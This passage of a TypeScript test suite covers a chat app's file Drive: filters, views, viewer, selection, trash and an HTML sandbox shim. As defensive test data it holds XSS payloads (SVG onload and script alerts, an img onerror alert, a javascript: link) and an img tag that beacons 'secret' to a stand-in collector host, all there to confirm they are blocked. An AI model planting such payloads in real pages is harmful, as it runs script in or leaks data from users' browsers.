    expect(within(menu).getByRole("menuitemcheckbox", { name: "Pessoas" }).getAttribute("aria-checked")).toBe("false");
    await pressEscape();
    expect(names()).toHaveLength(5);
    expect(screen().getByRole("button", { name: "Quem fez: Agentes" })).toBeTruthy();
    await click(screen().getByRole("button", { name: "Limpar Agentes" }));
    await settle(4);
    expect(screen().queryByRole("button", { name: "Quem fez: Agentes" })).toBeNull();
    expect(screen().getByRole("button", { name: "Filtro" }).textContent).toBe("Filtro");
  });

  test("filter by person or agent and by channel", async () => {
    const { api } = await goDrive();
    const list = await api.artifacts.list(ORG_ID);
    const doc = list.find((a) => a.kind === "document") as Artifact;
    // Under "Quem fez", past Agentes and Pessoas: each agent and person, with their avatars.
    const menu = await filterMenu();
    expect(menu.querySelector(".ac-avatar--agent")).not.toBeNull();
    await pressEscape();
    // The person who edited the report (v2) finds it.
    const me = (await api.account.me())?.user.name ?? "";
    await filterBy(me);
    expect(names()).toEqual([doc.title]);
    expect(screen().getByRole("button", { name: `Quem fez: ${me}` })).toBeTruthy();

    const channels = await api.chat.channels(ORG_ID);
    const home = channels.find((c) => c.id === doc.channelId);
    const elsewhere = channels.find((c) => c.id !== doc.channelId);
    await filterBy(elsewhere?.name ?? "");
    expect(screen().getByText("Nenhum arquivo com esses filtros.")).toBeTruthy();
    expect(screen().getByRole("button", { name: `Canal: #${elsewhere?.name}` })).toBeTruthy();
    // Several channels: any of them, each with its chip.
    await filterBy(home?.name ?? "");
    expect(names()).toEqual([doc.title]);
    expect(screen().getByRole("button", { name: `Canal: #${home?.name}` })).toBeTruthy();
  });

  test("a conversation's See all: ?in= opens the Drive on that channel's files, or a DM's, each with its chip", async () => {
    const api = createFakeApi(seedState(), { seed: true });
    const home = (await api.artifacts.list(ORG_ID))[0]?.channelId ?? "";
    const channel = (await api.chat.channels(ORG_ID)).find((c) => c.id === home);
    await goDrive({ api, path: `?in=${home}` });
    expect(names().length).toBeGreaterThan(0);
    expect(screen().getByRole("button", { name: `Canal: #${channel?.name}` })).toBeTruthy();
    cleanup();
    // A DM isn't a channel to pick in the menu: its chip names who it is with.
    const dmApi = createFakeApi(seedState(), { seed: true });
    const dm = (await dmApi.dms.open(ORG_ID, { agentId: ATLAS_ID })).channelId;
    const content = { kind: "document" as const, markdown: "x" };
    await dmApi.artifacts.create(ORG_ID, { title: "Notas da DM", channelId: dm, content });
    await goDrive({ api: dmApi, path: `?in=${dm}` });
    expect(names()).toEqual(["Notas da DM"]);
    expect(screen().getByRole("button", { name: "Mensagem direta: Atlas" })).toBeTruthy();
  });

  // The worst case for CI's geometry check (the capture keeps each of these screens): German words, a long channel,
  // a chip for every kind of filter, the filter menu open, then Japanese. One toolbar, on two rows only where one
  // can't hold it.
  test("German and Japanese with every filter in use: still one toolbar, Typ in the filter menu", async () => {
    const state = seedState();
    const eng = state.channels.find((c) => c.id === ENG_ID);
    if (eng) eng.name = "produkteinfuehrung-herbstkampagne-2026";
    const { services, api } = await goDrive({ api: createFakeApi(state, { seed: true }) });
    await showIn(services, "de");
    // Typ first, while every kind is there to pick.
    const menu = await filterMenu("Filtern");
    for (const kind of [/^Dokumente/, /^Codeänderungen/])
      await click(within(menu).getByRole("menuitemcheckbox", { name: kind }));
    await pressEscape();
    await settle(4);
    await filterBy("produkteinfuehrung-herbstkampagne-2026", "Filtern");
    const me = (await api.account.me())?.user.name ?? "";
    await filterBy(me, "Filtern");
    expect(screen().getByRole("button", { name: "Typ: Codeänderungen" })).toBeTruthy();
    expect(screen().getByRole("button", { name: "Kanal: #produkteinfuehrung-herbstkampagne-2026" })).toBeTruthy();
    // The menu open over its chips, as someone adding one more filter sees it.
    await filterMenu("Filtern");
    expect(document.querySelectorAll(".drive .ac-toolbar")).toHaveLength(1);
    await pressEscape();
    await showIn(services, "ja");
    expect(screen().getByRole("searchbox", { name: "ファイルを検索" })).toBeTruthy();
  });

  test("empty state when there is nothing yet", async () => {
    await goDrive({ seed: false });
    expect(screen().getByText("Tudo o que o time cria, num só lugar")).toBeTruthy();
    expect(document.querySelector(".ac-empty__text")?.textContent).toBe(
      "Os arquivos de agentes e pessoas ficam aqui. Envie os seus ou arraste para esta página.",
    );
    // One way to upload, in the middle of the page.
    expect(screen().getAllByRole("button", { name: "Enviar arquivo" })).toHaveLength(1);
    // No line under the title restates the page's name.
    expect(document.querySelector(".ac-pagehead__meta")).toBeNull();
  });

  test("grid or list, remembered", async () => {
    await goDrive();
    const view = within(await display()).getByRole("group", { name: "Visualização" });
    expect(within(view).getByRole("button", { name: "Grade" }).getAttribute("aria-pressed")).toBe("true");
    await click(within(view).getByRole("button", { name: "Lista" }));
    await settle(2);
    expect(screen().getByRole("button", { name: "Exibição: Lista · Data" })).toBeTruthy();
    await pressEscape();
    expect(document.querySelector(".drive-grid")).toBeNull();
    expect(document.querySelectorAll(".drive-list .drive-row")).toHaveLength(5);
    expect(localStorage.getItem("agentes.drive.view")).toBe("list");
    // Rows keep the same actions: the "…" menu per file.
    expect(screen().getByRole("button", { name: "Mais ações: Organograma do time" })).toBeTruthy();
    cleanup();

    await goDrive();
    expect(document.querySelector(".drive-grid")).toBeNull();
    expect(names()).toHaveLength(5);
  });

  test("group by channel or none, sort by name", async () => {
    await goDrive();
    await choose("Agrupar por", "Sem grupos");
    expect(document.querySelectorAll(".drive-group__head")).toHaveLength(0);
    await choose("Ordenar por", "Nome");
    expect(names()).toEqual([
      "Corrige o checkout com carrinho vazio",
      "Organograma do time",
      "Painel de erros da semana",
      "Pedidos mais comuns nos reviews",
      "Relatório de incidente: checkout",
    ]);
    await choose("Agrupar por", "Canal");
    expect(document.querySelector(".drive-group__head .ac-grouphead__title")?.textContent).toMatch(/^#/);
  });

  test("a click opens the file in the viewer at once, with no details dialog before it", async () => {
    await goDrive();
    // The card says it opens a dialog (checked before: the open modal hides the page behind it).
    expect(card("Organograma do time").getAttribute("aria-haspopup")).toBe("dialog");
    await click(card("Organograma do time"));
    await settle(6);
    const viewer = screen().getByRole("dialog", { name: "Organograma do time" });
    expect(viewer.querySelector(".ac-details__title")?.textContent).toBe("Organograma do time");
    // The file itself, its actions in its ⋯: no step with "Abrir" in between.
    expect(document.querySelector(".drive-details")).toBeNull();
    expect(within(viewer).queryByRole("button", { name: "Abrir" })).toBeNull();
    expect(within(viewer).getByRole("button", { name: MORE }).getAttribute("aria-haspopup")).toBe("menu");

    // Esc closes it.
    await keyDown("Escape");
    await settle(2);
    expect(screen().queryByRole("dialog", { name: "Organograma do time" })).toBeNull();
  });

  test("the viewer's head keeps Baixar and Compartilhar; its ⋯ starts with Copiar link", async () => {
    await goDrive();
    await click(card("Organograma do time"));
    await settle(6);
    const viewer = screen().getByRole("dialog", { name: "Organograma do time" });
    const head = within(viewer.querySelector(".ac-details__actions") as HTMLElement);
    expect(head.getAllByRole("button").map((b) => b.getAttribute("aria-label") ?? b.textContent)).toEqual([
      "Baixar",
      "Compartilhar",
      "Mais ações: Organograma do time",
    ]);
    const entries = await menuItems(viewer, MORE);
    expect(entries[0]).toBe("Copiar link interno");
  });

  /** A file Atlas left in its DM with me, and one in the Drive only. */
  const withDmFile = async () => {
    const state = seedState();
    state.dms.push({
      channelId: "dm-atlas",
      with: { type: "agent", id: ATLAS_ID, name: "Atlas", handle: "atlas" },
    });
    const api = createFakeApi(state);
    await api.artifacts.create(ORG_ID, {
      title: "Rascunho da proposta",
      channelId: "dm-atlas",
      // A file the viewer opens (a document is a live file with a page of its own, ADR 0200).
      content: { kind: "table", columns: ["Item", "Valor"], rows: [["Proposta", "1"]] },
    });
    await api.artifacts.create(ORG_ID, {
      title: "Manual do time",
      content: { kind: "table", columns: ["Passo", "Quem"], rows: [["Abrir o turno", "Walter"]] },
    });
    return goDrive({ api });
  };

  test("a DM's file: in Privado, says only the two of us see it, and opens that DM (never a channel)", async () => {
    const { router } = await withDmFile();
    // Its own section, last, apart from what the team sees, what it means behind its ⓘ.
    const heads = Array.from(document.querySelectorAll(".drive-group__head .ac-grouphead__title"));
    const last = heads.at(-1) as HTMLElement;
    expect(last.querySelector(".ac-hintline > :first-child")?.textContent).toBe("Privado");
    expect(within(last).getByRole("button", { name: "Sobre Privado" })).toBeTruthy();
    const privateSection = document.querySelectorAll(".drive-group")[heads.length - 1] as HTMLElement;
    expect(within(privateSection).getByRole("button", { name: "Rascunho da proposta" })).toBeTruthy();
    expect(within(privateSection).queryByRole("button", { name: "Manual do time" })).toBeNull();
    // Who sees it: a lock beside who made it, the words in its hint, never a line of the card.
    const lock = within(privateSection).getByRole("button", { name: "Quem vê" });
    expect(document.getElementById(lock.getAttribute("aria-describedby") ?? "")?.textContent).toBe("Só você e Atlas");
    expect(lock.closest(".drive-card__meta")).not.toBeNull();

    await click(card("Rascunho da proposta"));
    await settle(6);
    const panel = screen().getByRole("dialog", { name: "Rascunho da proposta" });
    await pick(panel, MORE, "Abrir a conversa");
    await settle(4);
    expect(router.state.location.pathname).toBe(`/org/${ORG_ID}/dm/agent/${ATLAS_ID}`);
  });

  test("a DM's file in the list: who sees it in Onde, and on the line under its name where Onde folds away", async () => {
    await withDmFile();
    await click(within(await display()).getByRole("button", { name: "Lista" }));
    await pressEscape();
    const row = (title: string) => screen().getByRole("button", { name: title }).closest(".drive-row") as HTMLElement;
    const mine = row("Rascunho da proposta");
    expect(mine.querySelector(".drive-row__where")?.textContent).toBe("Só você e Atlas");
    // A narrower page hides Onde: the line under the name says it.
    expect(mine.querySelector(".drive-row__seen")?.textContent).toMatch(/Só\svocê\se\sAtlas/);
    const team = row("Manual do time");
    expect(team.querySelector(".drive-row__seen")).toBeNull();
    expect(team.querySelector(".drive-row__mobile")?.textContent).toContain("Walter");
  });

  test("an uploaded SVG opens as a picture that runs nothing; an uploaded .mmd as its diagram", async () => {
    const api = createFakeApi(seedState());
    const svg = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(2)</script></svg>';
    const logo = await api.artifacts.upload(ORG_ID, new File([svg], "logo.svg", { type: "image/svg+xml" }));
    const flow = await api.artifacts.upload(ORG_ID, new File(["flowchart TD\n  A --> B"], "flow.mmd"));
    const { router } = await goDrive({ api, path: `?artifact=${logo.id}` });
    await settle(6);
    const dialog = () => screen().getByRole("dialog");
    // An <img> of a data: address: never the page's own markup, never a blob of the app's.
    const picture = dialog().querySelector(".file-view img");
    expect(picture?.getAttribute("src")).toBe(`data:image/svg+xml;charset=utf-8,${encodeURIComponent(svg)}`);
    expect(document.querySelector("[onload]")).toBeNull();
    await act(async () => router.navigate({ href: `/org/${ORG_ID}/drive?artifact=${flow.id}` }));
    await settle(8);
    expect(dialog().querySelector(".file-view img")?.getAttribute("src")).toStartWith("data:image/svg+xml");
    expect(dialog().querySelector(".file-view pre.file-view__text")).toBeNull();
  });

  test("a private channel's file in the viewer: where it came from is a link among the words, who sees it a lock", async () => {
    const state = seedState();
    // Short: a name long enough to wrap the head at 320 wraps the Drive's 138px cards behind the viewer to 3+ lines
    // too. The story PrivateFileViewer shows a long one.
    const name = "diretoria";
    state.channels.push({
      id: "c-long",
      name,
      topic: "",
      visibility: "private",
      isMember: true,
      createdAt: new Date().toISOString(),
    });
    const api = createFakeApi(state);
    await api.artifacts.create(ORG_ID, {
      title: "Orçamento do trimestre",
      channelId: "c-long",
      content: { kind: "table", columns: ["Item", "Valor"], rows: [["Caixa", "1"]] },
    });
    const { router } = await goDrive({ api });
    await click(card("Orçamento do trimestre"));
    await settle(6);
    const panel = screen().getByRole("dialog", { name: "Orçamento do trimestre" });
    // A long name wraps within the head, never past the dialog's edge: the place is a link among the line's words (a
    // button's box took whole lines of its own); who sees it is a lock whose hint says it, the channel named once.
    const where = within(panel).getByRole("link", { name: `#${name}` });
    expect(where.classList).not.toContain("ac-link--action");
    const lock = within(panel).getByRole("button", { name: "Quem vê" });
    expect(document.getElementById(lock.getAttribute("aria-describedby") ?? "")?.textContent).toBe(
      `Membros de #${name}`,
    );
    // The place opens the channel, the viewer closing behind it.
    await click(within(panel).getByRole("link", { name: `#${name}` }));
    await settle(4);
    expect(router.state.location.pathname).toBe(`/org/${ORG_ID}/c/c-long`);
    expect(screen().queryByRole("dialog", { name: "Orçamento do trimestre" })).toBeNull();
  });

  test("a shared link opens the viewer directly", async () => {
    const first = await goDrive();
    const table = (await first.api.artifacts.list(ORG_ID)).find((a) => a.kind === "table") as Artifact;
    cleanup();
    // Links are per tab (mock store), so check with the same client.
    await goDrive({ api: first.api, path: `?artifact=${table.id}` });
    expect(screen().getByRole("dialog", { name: "Pedidos mais comuns nos reviews" })).toBeTruthy();
  });

  test("multi-select: checkbox, ⌘-click, ⌘A and Esc; the bar downloads, copies links and trashes", async () => {
    const { state } = await goDrive();
    await click(screen().getByRole("checkbox", { name: "Selecionar Organograma do time" }));
    const bar = () => screen().getByRole("toolbar", { name: "Seleção" });
    expect(bar().textContent).toContain("1 selecionado");
    // While selecting, a click selects (the file doesn't open).
    await act(async () => fireEvent.click(card("Pedidos mais comuns nos reviews"), { metaKey: true }));
    expect(bar().textContent).toContain("2 selecionados");
    expect(screen().queryByRole("dialog")).toBeNull();

    await pick(bar(), /^Mais/, "Copiar links internos");
    await settle(2);
    expect(copied[0]?.split("\n")).toHaveLength(2);
    await click(within(bar()).getByRole("button", { name: "Baixar" }));
    await settle(4);
    expect(saved.map((s) => s.name).sort()).toEqual(["organograma-do-time.mmd", "pedidos-mais-comuns-nos-reviews.csv"]);
    // The browser says nothing until the server answers: the toast does, once for both.
    expect(screen().getAllByText("Baixando…")).toHaveLength(1);

    await click(within(bar()).getByRole("button", { name: "Mover para a lixeira" }));
    const confirm = screen().getByRole("dialog", { name: "Mover 2 arquivos para a lixeira?" });
    await click(within(confirm).getByRole("button", { name: "Mover para a lixeira" }));
    await settle(5);
    expect(state.calls.filter((c) => c.method === "artifacts.remove")).toHaveLength(2);
    expect(names()).toHaveLength(3);
    expect(screen().queryByRole("toolbar", { name: "Seleção" })).toBeNull();
    await click(screen().getByRole("button", { name: "Desfazer" }));
    await settle(5);
    expect(state.calls.filter((c) => c.method === "artifacts.restore")).toHaveLength(2);
    expect(names()).toHaveLength(5);

    // ⌘A selects everything shown; Esc clears.
    await keyDown("a", { metaKey: true });
    expect(bar().textContent).toContain("5 selecionados");
    await keyDown("Escape");
    expect(screen().queryByRole("toolbar", { name: "Seleção" })).toBeNull();
  });

  test("Shift on a checkbox picks the range from the last pick; the bar's Selecionar os N takes everything shown", async () => {
    await goDrive();
    const boxes = () => screen().getAllByRole("checkbox", { name: /^Selecionar (?!os )/ });
    const [first, , third] = boxes();
    if (!first || !third) throw new Error("three items expected");
    await click(first);
    await act(async () => fireEvent.click(third, { shiftKey: true }));
    const bar = () => screen().getByRole("toolbar", { name: "Seleção" });
    expect(bar().textContent).toContain("3 selecionados");
    expect(boxes().map((b) => b.getAttribute("aria-checked"))).toEqual(["true", "true", "true", "false", "false"]);
    await click(within(bar()).getByRole("checkbox", { name: "Selecionar os 5" }));
    expect(bar().textContent).toContain("5 selecionados");
    // Everything picked: the box is checked.
    expect(within(bar()).getByRole("checkbox", { name: "Selecionar os 5" }).getAttribute("aria-checked")).toBe("true");
  });

  test("the list's head checkbox: all, some (a dash) and none", async () => {
    await goDrive();
    await click(within(await display()).getByRole("button", { name: "Lista" }));
    await pressEscape();
    const all = screen().getByRole("checkbox", { name: "Selecionar os 5" });
    expect(all.closest(".drive-table__head")).not.toBeNull();
    expect(all.getAttribute("aria-checked")).toBe("false");
    await click(all);
    expect(screen().getByRole("toolbar", { name: "Seleção" }).textContent).toContain("5 selecionados");
    expect(all.getAttribute("aria-checked")).toBe("true");
    const [one] = screen().getAllByRole("checkbox", { name: /^Selecionar (?!os )/ });
    if (!one) throw new Error("an item expected");
    await click(one);
    expect(all.getAttribute("aria-checked")).toBe("mixed");
    await click(all);
    await click(all);
    expect(screen().queryByRole("toolbar", { name: "Seleção" })).toBeNull();
  });
});

describe("artifact helpers", () => {
  const patch = "@@ -1,3 +1,3 @@\n a\n-b\n+B\n c\n";
  test("patch parsing, counts and side-by-side pairing", () => {
    expect(patchCounts(patch)).toEqual({ added: 1, removed: 1 });
    const lines = parsePatch(patch);
    expect(lines.map((l) => [l.kind, l.old, l.new])).toEqual([
      ["hunk", null, null],
      ["same", 1, 1],
      ["del", 2, null],
      ["add", null, 2],
      ["same", 3, 3],
    ]);
    const rows = sideBySide(lines);
    expect(rows[2]).toEqual({ left: { n: 2, text: "b", kind: "del" }, right: { n: 2, text: "B", kind: "add" } });
  });

  test("CSV quoting and number-aware sort", () => {
    expect(toCsv(["a", "b"], [["1,5", 'diz "oi"']])).toBe('a,b\n"1,5","diz ""oi"""');
    expect(sortRows([["10"], ["9"], ["1.200,5"]], 0, "asc", "pt-BR").map((r) => r[0])).toEqual(["9", "10", "1.200,5"]);
  });

  test("Drive arrangement: groups by date, sorts by name, shift ranges, days left in the trash", () => {
    const now = new Date("2026-10-16T12:00:00");
    const at = (id: string, title: string, iso: string) =>
      ({
        id,
        title,
        kind: "document",
        updatedAt: iso,
        channelId: null,
        createdBy: { type: "agent", id: "a" },
        audience: { kind: "workspace" },
      }) as Artifact;
    const list = [
      at("1", "b", "2026-10-16T09:00:00"),
      at("2", "a", "2026-10-13T09:00:00"),
      at("3", "c", "2026-09-01T09:00:00"),
    ];
    expect(groupArtifacts(list, "date", now).map((s) => [s.key, s.items.map((a) => a.id)])).toEqual([
      ["today", ["1"]],
      ["week", ["2"]],
      ["earlier", ["3"]],
    ]);
    expect(groupArtifacts(list, "none", now)).toHaveLength(1);
    expect(groupArtifacts(list, "channel", now).map((s) => s.key)).toEqual([""]);
    expect(sortArtifacts(list, "name", "pt-BR").map((a) => a.title)).toEqual(["a", "b", "c"]);
    expect(rangeOf(["1", "2", "3", "4"], "3", "1")).toEqual(["1", "2", "3"]);
    expect(rangeOf(["1", "2"], null, "2")).toEqual(["2"]);
    expect(daysLeft("2026-10-19T12:00:00", now)).toBe(3);
    expect(daysLeft("2026-10-01T12:00:00", now)).toBe(0);
  });

  test("private files get a section of their own; each file opens where it came from", () => {
    const now = new Date("2026-10-16T12:00:00");
    const file = (id: string, audience: Artifact["audience"], channelId: string | null = "c", threadId = null) =>
      ({
        id,
        title: id,
        kind: "document",
        updatedAt: "2026-10-16T09:00:00",
        channelId,
        threadId,
        createdBy: { type: "agent", id: "a" },
        audience,
      }) as unknown as Artifact;
    const dm = file("dm", { kind: "dm", with: { type: "person", id: "u2" } });
    const locked = file("locked", { kind: "channel", name: "x", private: true });
    const open = file("open", { kind: "channel", name: "eng", private: false });
    const drive = file("drive", { kind: "workspace" }, null);
    expect(driveSections([dm, open, locked, drive], "date", now).map((s) => [s.key, s.items.map((a) => a.id)])).toEqual(
      [
        ["today", ["open", "drive"]],
        ["private", ["dm", "locked"]],
      ],
    );
    expect(driveSections([open], "none", now).map((s) => s.key)).toEqual([""]);
    expect(artifactPlace(dm)).toEqual({ to: "/org/$orgId/dm/person/$userId", params: { userId: "u2" } });
    expect(artifactPlace(open)).toEqual({ to: "/org/$orgId/c/$channelId", params: { channelId: "c" } });
    expect(artifactPlace({ ...dm, threadId: "root" })).toEqual({
      to: "/org/$orgId/threads/$threadId",
      params: { threadId: "root" },
    });
    expect(artifactPlace(drive)).toBeNull();
    expect(artifactPlace(file("gone", { kind: "dm", with: null }))).toBeNull();
    // An archived agent's or a departed person's DM can't be opened: no button, never an error page.
    expect(artifactPlace(file("archived", { kind: "dm", with: { type: "agent", id: "a" }, gone: true }))).toBeNull();
  });

  test("document preview skips marks and code", () => {
    expect(documentPreview("# Título\n\n```\ncode\n```\n- **um**\n- dois\n")).toEqual(["Título", "um", "dois"]);
  });

  test("Markdown never interprets HTML and only links http(s)", () => {
    const { container } = render(
      <Markdown source={'<img src=x onerror="alert(1)">\n\n[ok](https://a.example) [no](javascript:alert(1))'} />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("<img src=x");
    const links = container.querySelectorAll("a");
    expect(links).toHaveLength(1);
    expect(links[0]?.getAttribute("href")).toBe("https://a.example");
    expect(links[0]?.getAttribute("rel")).toBe("noopener noreferrer");
    expect(parseMarkdown("| a | b |\n|---|---|\n| 1 | 2 |")[0]).toEqual({
      type: "table",
      header: ["a", "b"],
      rows: [["1", "2"]],
      align: ["right", "right"],
    });
  });
});

describe("deleting a file", () => {
  const goDrive = async () => {
    const state = seedState();
    const api = createFakeApi(state);
    const r = await renderApp(`/org/${ORG_ID}/drive`, { api });
    await settle(8);
    return { ...r, api, state };
  };
  test("the viewer header: the name, Baixar ▾, one Editar como planilha, and the ⋯ ending in Mover para a lixeira", async () => {
    await openChannel();
    const dialog = await openCard("Pedidos mais comuns nos reviews");
    expect(dialog.querySelector(".ac-details__title")?.textContent).toBe("Pedidos mais comuns nos reviews");
    expect(within(dialog).getByRole("button", { name: "Baixar" }).getAttribute("title")).toBe("Baixar");
    expect(within(dialog).queryByRole("button", { name: "Baixar PDF" })).toBeNull();
    const entries = await menuItems(dialog, MORE);
    expect(entries).not.toContain("Editar");
    expect(within(dialog).getByRole("button", { name: "Editar como planilha" })).toBeTruthy();
    expect(entries.at(-1)).toBe("Mover para a lixeira");
  });

  test("Mover para a lixeira asks, naming the file; then 'Movido para a lixeira · Desfazer' restores it", async () => {
    const { state } = await goDrive();
    // From the open file's ⋯.
    await click(screen().getByRole("button", { name: "Organograma do time" }));
    await settle(6);
    const panel = screen().getByRole("dialog", { name: "Organograma do time" });
    await pick(panel, MORE, "Mover para a lixeira");
    const confirm = screen().getByRole("dialog", { name: "Mover “Organograma do time” para a lixeira?" });
    expect(confirm.textContent).toContain("lixeira por 30 dias");
    await click(within(confirm).getByRole("button", { name: "Mover para a lixeira" }));
    await settle(5);
    expect(state.calls.some((c) => c.method === "artifacts.remove")).toBe(true);
    expect(screen().queryByRole("button", { name: "Organograma do time" })).toBeNull();
    expect(screen().queryByRole("dialog", { name: "Organograma do time" })).toBeNull();
    expect(screen().getByText("Movido para a lixeira")).toBeTruthy();
    await click(screen().getByRole("button", { name: "Desfazer" }));
    await settle(5);
    expect(state.calls.some((c) => c.method === "artifacts.restore")).toBe(true);
    expect(screen().getByRole("button", { name: "Organograma do time" })).toBeTruthy();
  });

  test("Lixeira lists deleted files with Restaurar", async () => {
    const { api } = await goDrive();
    const list = await api.artifacts.list(ORG_ID);
    const chart = list.find((a) => a.title === "Organograma do time") as Artifact;
    await act(async () => api.artifacts.remove(ORG_ID, chart.id));
    await pick(document.querySelector(".ac-pagehead") as HTMLElement, "Mais opções", "Lixeira");
    await settle(4);
    expect(screen().getByRole("heading", { level: 1, name: "Lixeira do Drive" })).toBeTruthy();
    expect(screen().getByText("Organograma do time")).toBeTruthy();
    // The day it goes for good, beside how long ago it was deleted.
    const [gone] = await api.artifacts.trash(ORG_ID);
    expect(document.querySelector(".trash-list__meta")?.textContent).toEndWith(
      ` · some em ${formatShortDate("pt-BR", gone?.purgeAt ?? "")}`,
    );
    await click(screen().getByRole("button", { name: "Restaurar" }));
    await settle(4);
    expect(screen().getByText("A lixeira está vazia.")).toBeTruthy();
  });

  test("Apagar para sempre, after a confirmation, takes it out of the trash", async () => {
    const { api, state } = await goDrive();
    const chart = (await api.artifacts.list(ORG_ID)).find((a) => a.title === "Organograma do time") as Artifact;
    await act(async () => api.artifacts.remove(ORG_ID, chart.id));
    await pick(document.querySelector(".ac-pagehead") as HTMLElement, "Mais opções", "Lixeira");
    await settle(4);
    // Who may restore and the storage are the header's ⓘ, not a card over the list.
    expect(hintOf("Lixeira do Drive").text).toContain("não contam no armazenamento");
    expect(shownText(document.body)).not.toContain("não contam no armazenamento");
    await click(screen().getByRole("button", { name: "Apagar para sempre: Organograma do time" }));
    const confirm = screen().getByRole("dialog", { name: "Apagar “Organograma do time” para sempre?" });
    await click(within(confirm).getByRole("button", { name: "Apagar para sempre" }));
    await settle(5);
    expect(state.calls.filter((c) => c.method === "artifacts.purge")).toHaveLength(1);
    expect(screen().getByText("A lixeira está vazia.")).toBeTruthy();
  });

  test("a chat card for a deleted file is a quiet 'Arquivo removido'", async () => {
    const { ArtifactCard } = await import("@/components/artifacts/ArtifactCard");
    expect(ArtifactCard).toBeTruthy();
    const { artifactRefs } = await import("@agenteschat/client/lib/artifacts");
    expect(artifactRefs({ artifacts: [{ id: "x", deleted: true, title: "Relatório" }] })).toEqual([
      { id: "x", deleted: true, title: "Relatório" },
    ]);
  });
});

describe("html shim", () => {
  test("runs before the page, behind the policy", () => {
    const page = withShim("<!doctype html><html><head><title>x</title></head><body></body></html>");
    expect(page.startsWith('<!doctype html><html translate="no"><head>')).toBe(true);
    expect(page.indexOf("Content-Security-Policy")).toBeLessThan(page.indexOf("<script>"));
    expect(page.indexOf("<script>")).toBeLessThan(page.indexOf("<title>"));
    expect(withShim("<h1>a</h1>").indexOf("<script>")).toBeLessThan(withShim("<h1>a</h1>").indexOf("<h1>"));
  });

  test("a chat card's preview loads nothing from the network, its policy before anything of the page", () => {
    const hostile = `<!doctype html><img src="https://collect.example.net/?d=secret"><html><head><title>x</title></head></html>`;
    const preview = withShim(hostile);
    const policy = `<meta http-equiv="Content-Security-Policy" content="${PAGE_CSP}">`;
    expect(preview.indexOf(policy)).toBeGreaterThan(-1);
    expect(preview.indexOf(policy)).toBeLessThan(preview.indexOf("<img"));
    expect(preview.indexOf(policy)).toBeLessThan(preview.indexOf("<script>"));
    expect(PAGE_CSP).toContain("default-src 'none'");
    expect(PAGE_CSP).not.toContain("http");
  });

  test("with scripts off the page is drawn, nothing runs, and the frame stays past the wait for a start", async () => {
    const create = URL.createObjectURL;
    const revoke = URL.revokeObjectURL;
    URL.createObjectURL = () => "blob:file-page";
    URL.revokeObjectURL = () => undefined;
    try {
      const { container } = render(<HtmlFrame html="<h1>x</h1>" title="card" thumbnail scripts={false} />);
      await settle(1);
      expect(container.querySelector("iframe")?.getAttribute("sandbox")).toBe("");
      // Such a page never says it started: it isn't taken for one the browser refused (READY_MS, 4 s).
      await act(() => new Promise((r) => setTimeout(r, 4500)));
      expect(container.querySelector("iframe")?.getAttribute("src")).toBe("blob:file-page");
    } finally {
      URL.createObjectURL = create;
      URL.revokeObjectURL = revoke;
    }
  }, 15_000);

  test("where a blob is refused, the frame's address stays small and the page reaches only the frame that asks", async () => {
    const create = URL.createObjectURL;
    // No blob URLs here: straight to the next way.
    (URL as { createObjectURL?: unknown }).createObjectURL = undefined;
    try {
      const html = `<h1>big</h1><!--${"x".repeat(200_000)}-->`;
      const { container } = render(<HtmlFrame html={html} title="card" thumbnail />);
      await settle(1);
      const src = container.querySelector("iframe")?.getAttribute("src") ?? "";
      expect(src.startsWith("data:text/html")).toBe(true);
      // WebKit keeps this address in every back-forward entry: it must not grow with the page.
      expect(src.length).toBeLessThan(2_000);
      const key = /agentesLoad:"([^"]+)"/.exec(decodeURIComponent(src))?.[1];
      const ask = (agentesLoad: unknown) => {
        const got: unknown[] = [];
        const source = { postMessage: (m: unknown) => got.push(m) } as unknown as MessageEventSource;
        window.dispatchEvent(new MessageEvent("message", { source, data: { agentesLoad } }));
        return got;
      };
      expect(ask("another")).toEqual([]);
      expect(ask(key)).toEqual([{ agentesPage: withShim(html) }]);
      // The page reloaded itself: it gets its content again.
      expect(ask(key)).toHaveLength(1);
      cleanup();
      expect(ask(key)).toEqual([]);
    } finally {
      URL.createObjectURL = create;
    }
  });

  test("the card's frame loads the page behind the policy", async () => {
    const pages: Blob[] = [];
    const create = URL.createObjectURL;
    URL.createObjectURL = (b: Blob | MediaSource) => {
      pages.push(b as Blob);
      return `blob:page-${pages.length}`;
    };
    try {
      const html = "<!doctype html><html><head></head><body>x</body></html>";
      render(<HtmlFrame html={html} title="card" thumbnail />);
      await settle(1);
      const card = await pages[0]?.text();
      expect(card?.indexOf(PAGE_CSP)).toBeGreaterThan(-1);
      expect(card?.indexOf(PAGE_CSP)).toBeLessThan(card?.indexOf("<body>") ?? -1);
    } finally {
      URL.createObjectURL = create;
    }
  });
});
